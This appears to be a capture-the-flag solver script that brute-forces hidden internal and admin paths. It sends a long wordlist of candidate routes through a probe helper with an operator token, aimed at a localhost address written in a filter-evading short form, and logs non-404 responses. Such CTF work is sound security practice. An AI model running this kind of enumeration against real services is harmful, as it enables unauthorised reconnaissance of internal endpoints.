import sys,time,json
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
OP=token("operator")
words=["room","rooms","decisions","decision","decision-room","decisions-room","decision-maker","decision-makers","deciders","decider","decide","boardroom","board-room","board","warroom","war-room","situation-room","control-room","command-center","backoffice","back-office","backoffice-admin","admin","admin-only","flag","secret","secrets","config","status","health","state","session","me","whoami","invite","render","preview","warmup","cache","upstreams","operator","operators","staff","hq","headquarters","council","chamber","panel","console","dashboard","enter","access","grant","proof","prove","reach","vault","sanctum","inner","inner-sanctum","bridge","tank","floor","summit","conclave","tribunal","resolution","resolutions","directors","executive","exec","executive-room","owners","founders","principals","stewards","trustees","noc","soc","mission-control","ops","ops-room","internal","local","private","hidden","manage","management","runtime","orchestrator","renderer","worker","service","root","debug","env","version","info","the-room","the-room-where-it-happens","room-of-decisions","where-it-happens","real-decisions","war-council","council-chamber","board-of-directors","chief-of-staff","chiefofstaff","ceo","president","chair","chairman","leadership"]
paths=[]
for pre in ["/internal","/api/internal"]:
    for w in words:
        paths.append(pre+w)
extras=["/internal-room","/internal-decisions","/internal-backoffice","/internal-admin","/internal-flag","/internal-config","/internal-health","/internal-status","/internal-state","/internal-session","/internal-me","/internal-whoami","/internal-invite","/internal-render","/internal-preview","/internal-warmup","/internal-cache","/internal-probe","/internal-api","/internal/","/_room","_decisions","_backoffice","__room","__decisions","__backoffice","_admin","__admin","_flag","__flag","/local","/private","/hidden","/manage","/management","/local/room","/local/decisions","/local/backoffice","/localhost","/debug/routes","/routes","/url_map","/__routes__","/_debug",
"/internal/decision-maker","/internal/decision-makers","/internal/deciders","/internal/the-room","/internal/real-decisions","/internal/room-of-decisions","/internal/war-council","/internal/board-of-directors","/internal/chief-of-staff","/internal/executive-room","/internal/board-room","/internal/backoffice-admin","/internal/admin-only",
"/the-room","/room-of-decisions","/real-decisions","/decision-makers","/deciders","/decision-maker","/board","/directors","/trustees","/principals","/stewards","/owners","/founders","/partners","/executives","/chair","/chairman","/ceo","/president","/chief-of-staff","/leadership"]
for e in extras:
    paths.append(e if e.startswith("/") else "/"+e)
plain=["room","decisions","backoffice","admin","flag","secret","boardroom","warroom","control-room","situation-room","command-center","hq","executive","vault","sanctum","panel","console","board","the-room","real-decisions","decision-makers","war-council","council-chamber"]
for w in plain: paths.append("/"+w)
seen=set(); out=[]
for p in paths:
    if p not in seen: seen.add(p); out.append(p)
print("total",len(out),flush=True)
def is404(b):
    return '"status":404' in b and "404 Not Found" in b
for p in out:
    st,b=probe("http://127.1:3000"+p, OP)
    if st!=-1 and not is404(b):
        print("HIT",p,"outer",st,"->",b[:300].replace("\n"," "),flush=True)
    time.sleep(0.42)
print("DONE",len(out))
